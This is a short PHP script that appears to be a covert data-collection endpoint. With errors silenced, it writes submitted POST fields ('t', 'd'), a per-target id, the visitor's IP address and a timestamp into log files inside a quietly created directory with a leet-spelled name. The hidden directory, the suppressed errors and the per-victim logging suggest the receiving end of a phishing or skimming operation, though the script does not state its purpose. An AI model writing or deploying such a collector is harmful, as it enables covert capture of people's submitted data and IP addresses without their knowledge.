<?php
error_reporting(0);
@mkdir(__DIR__."/fp_l0gz",0755,true);
$v=preg_replace('/[^a-z0-9]/i','',$_POST['v']??'x');
$row=['t'=>$_POST['t']??'','d'=>$_POST['d']??'','ip'=>$_SERVER['REMOTE_ADDR'],'ts'=>date('c')];
file_put_contents(__DIR__."/fp_l0gz/$v.log",json_encode($row)."\n",FILE_APPEND);